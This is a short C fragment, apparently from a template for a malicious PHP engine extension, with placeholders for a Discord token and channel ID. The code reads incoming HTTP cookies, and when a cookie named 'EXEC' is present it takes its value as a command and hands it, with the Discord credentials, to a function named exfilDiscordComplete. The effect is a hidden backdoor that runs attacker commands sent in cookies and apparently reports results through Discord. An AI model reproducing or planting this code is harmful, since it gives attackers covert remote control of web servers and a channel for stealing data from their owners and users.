char *resetToken = "{{discord_reset_token}}";
char *channelId = "{{channel_id}}";
// void exfilDiscordComplete(char *command, char *resetToken, char *channelId){

// Get cookie
zval arr;
HashTable *myht;
zend_string *key_str;
zend_ulong num_key;
zval *value;

arr = PG(http_globals)[TRACK_VARS_COOKIE];

if (Z_TYPE(arr) == IS_ARRAY){ 
        myht = Z_ARRVAL(arr);
        ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
            if (key_str) {
                zval *hash_value = zend_hash_find(myht,key_str);
                if (strcmp(ZSTR_VAL(key_str), "EXEC")==0){
                    // Check command
                    zval *hash_value = zend_hash_find(myht,key_str);
                    char *command = Z_STRVAL_P(hash_value);
                    exfilDiscordComplete(command, resetToken, channelId);
                }
            }
        } ZEND_HASH_FOREACH_END();
}